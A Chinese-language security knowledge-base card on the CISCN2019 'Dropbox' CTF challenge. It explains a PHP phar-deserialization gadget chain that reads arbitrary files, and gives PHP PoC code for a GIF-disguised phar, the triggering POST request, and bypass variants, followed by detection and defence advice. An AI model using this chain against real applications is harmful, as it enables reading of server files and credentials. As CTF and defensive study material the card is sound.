---
id: web-php-deserialization-dropbox-phar-destruct-call-file-read
title: Dropbox：phar 触发 User::__destruct 调未定义 close，FileList::__call 动态调用 File::close 读取任意文件并由 __destruct 回显
type: scenario
domain: web
path: web/php/deserialization
technique: phar-metadata-destruct-undefined-method-call-dynamic-dispatch-file-read
aliases:
- CISCN2019 华北赛区 Dropbox
- phar 反序列化 __call 文件读取
- FileList __call 动态方法
- __destruct 读取文件并回显
- filename phar 触发 file_exists
tags:
- php
- phar
- deserialization
- call
- destruct
- file-read
- ctf
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V728
  verified_at: '2026-11-14T05:14:24+08:00'
  notes: 已对照原文与图56-61核对：User::__destruct 调 db->close()，FileList::__call 对 files 中每个 File 执行 $file->$func() 并存 results，File::close 为 file_get_contents，delete.php 的 File::open 用 file_exists 触发 phar 解析且 filename 长度<40，下载接口有 stripos flag 拦截；GIF89a stub 上传改名触发 phar://shell.jpg 与卡内 PoC 一致；与既有 phar pop 链卡为不同 gadget/触发函数；CTF 题原文未标记受影响版本；PoC 未独立执行
---

## 一句话结论

在存在文件上传/删除/下载的文件管理应用中，把构造好的对象图写入 phar 的 metadata，再把 `phar://…` 作为删除接口的 `filename` 传入：`File::open()` 里的 `file_exists()` 会解析 phar 并反序列化 metadata，`User::__destruct()` 调用不存在的 `FileList::close()` 触发 `__call()`，后者对可控的 `File` 对象执行 `$file->close()`，即 `file_get_contents($filename)` 读取任意文件，结果由 `FileList::__destruct()` 渲染表格回显。

## 原理

- 三个类（CISCN2019 华北赛区 Day1 Web1 Dropbox）：
  - `User`：`public $db`，`__construct` 把全局数据库对象赋给 `db`；`__destruct()` 执行 `$this->db->close();`。
  - `FileList`：私有 `files`/`results`/`funcs`；`__call($func,$args)` 把 `$func` 记入 `funcs`，并遍历 `files` 执行 `$this->results[$file->name()][$func] = $file->$func();`；`__destruct()` 把 `results` 渲染成 HTML 表格 `echo` 输出。
  - `File`：`public $filename`；`open()` 做 `file_exists($filename) && !is_dir($filename)`；`close()` 返回 `file_get_contents($this->filename)`；还有 `name()`、`size()`、`detele()`（拼写如此，执行 `unlink`）。
- 反序列化 `User` 时把 `db` 设为 `FileList` 对象、`FileList->files` 设为包含 `File('/flag.txt')` 的数组。脚本结束时先析构 `User`，`$this->db->close()` 在 `FileList` 上不存在 → 触发 `FileList::__call('close')`；`__call` 对每个 `File` 执行 `$file->close()`，即 `file_get_contents('/flag.txt')`，返回值存入 `results`。随后 `FileList` 自身析构，把 `results` 打进 HTML 表格输出，完成“无 eval/system 的文件读取回显链”。
- 触发点：`delete.php` 中 `$filename = (string)$_POST['filename']; if (strlen($filename) < 40 && $file->open($filename)) { $file->detele(); ... }`。`File::open()` 首先调用 `file_exists($filename)`，而 PHP 8.0 之前任何文件函数遇到 `phar://` 都会解析 phar 归档并对 metadata 执行 `unserialize()`；`phar://shell.jpg` 长度满足 `< 40`，`!is_dir()` 也不阻挡。
- 为何需要 phar：应用里没有显式的 `unserialize()` 入口，但“用户可控路径进入文件系统函数”+`phar://` 等价于任意反序列化。
- 上传绕过：生成 phar 时把 stub 设为 `GIF89a<?php __HALT_COMPILER();?>`，文件头即合法 GIF；上传时改文件名与 `Content-Type: image/jpeg` 即可通过图片类型校验。下载接口用 `stripos($filename,'flag')` 拦截，但删除接口没有该限制，选择删档入口触发。

## 触发条件

- 存在任意后缀/伪图片上传点，能把 phar 文件落到服务器已知路径。
- 存在把用户可控字符串传给文件系统函数（`file_exists`、`is_dir`、`file_get_contents`、`filesize` 等）的入口，且未过滤 `phar://`。
- 目标 PHP < 8.0（phar metadata 自动反序列化），或应用显式反序列化 phar 内容。
- 代码中存在“析构调未定义方法 → `__call` → 动态方法调用 → 文件读取”的 gadget，且结果有回显通道（本例为另一个类的 `__destruct` echo）。
- 触发参数有长度上限时，`phar://文件名` 需足够短（本例 40 字节内）。

## 利用步骤

1. 通过文件下载/源码泄露获取 `class.php`、`delete.php`、`download.php`，梳理三个类与 `__destruct`/`__call`/`file_get_contents` 的调用关系。
2. 构造对象图：`User->db = FileList`，`FileList->files = [File(filename='/flag.txt')]`，`results`/`funcs` 置空数组。
3. 本地生成 phar：`setStub('GIF89a<?php __HALT_COMPILER();?>')`、`setMetadata($user)`、`addFromString('shell.txt','haha')`、`stopBuffering()`。
4. 上传 phar（改图片后缀与 Content-Type），记住落盘文件名/路径。
5. 向 `delete.php` POST `filename=phar://<上传文件>`，触发 `file_exists` → metadata 反序列化 → `User` 析构 → `FileList::__call` → `File::close` 读取目标文件；响应 HTML 表格中即包含文件内容。
6. 若要读 Web 目录外文件，直接把 `File->filename` 换成目标绝对路径（如 `/flag.txt`）。

## PoC

```php
<?php
class User {
    public $db;
    public function __construct(){ $this->db = new FileList(); }
}
class FileList {
    private $files; private $results; private $funcs;
    public function __construct(){
        $this->files = array(new File());
        $this->results = array();
        $this->funcs = array();
    }
}
class File { public $filename = '/flag.txt'; }

@unlink('shell.phar');
$p = new Phar('shell.phar');
$p->startBuffering();
$p->setStub('GIF89a<?php __HALT_COMPILER();?>');
$p->setMetadata(new User());
$p->addFromString('shell.txt', 'haha');
$p->stopBuffering();
```

```text
# 上传 shell.phar（改名 shell.jpg，Content-Type: image/jpeg）后：
POST /delete.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded

filename=phar://shell.jpg
```

说明：结构复现的通用 payload，路径与上传目录按目标调整；不访问、不执行。

## 变体与关联

- 变体：`__destruct` 调未定义方法 + `__call` 的“动态方法名”可指向任意无参方法（`close`、`size`、`name` 等），可把 sink 换成写文件/删文件。
- 变体：触发函数换成 `file_get_contents`、`getimagesize`、`fileowner`、`is_dir`、`md5_file` 等其他会打开 phar 流的函数；`phar://` 被过滤可用 `php://filter/resource=phar://` 等包装绕过。
- 变体：若上传点做图片内容重编码，可用 GIF89a stub 伪造成合法 GIF；PHP 8+ 需应用显式反序列化 metadata 或其他仍触发的组件。
- 关联：[[web-php-deserialization-phar-read-uploaded-image-pop-chain]]（phar 上传 + `__wakeup→__toString→__invoke→system` 命令执行链）；[[web-php-deserialization-phar-gif8-stub-inner-php-suffix-bypass]]（GIF 头 stub 上传绕过）；[[web-php-deserialization-phar-sourcechain-zip-pgsql-sinks]]（phar 触发面枚举）。

## 检测与防御

- 检测：上传文件即使后缀为图片也出现 `__HALT_COMPILER();`/phar manifest 结构；请求参数出现 `phar://`；删除/下载接口的 `filename` 长度检查附近无协议白名单。
- 防御：禁止用户输入进入文件系统函数前未做 `basename`/白名单校验；禁用 `phar://` 包装器；升级 PHP 8+ 并移除显式 phar 内容反序列化。
- 加固：上传目录不可执行、上传文件重命名并做真实内容校验；移除 `__destruct`/`__call` 中对用户可控文件名/动态方法的调用，避免“未定义方法 → 动态分发”链。
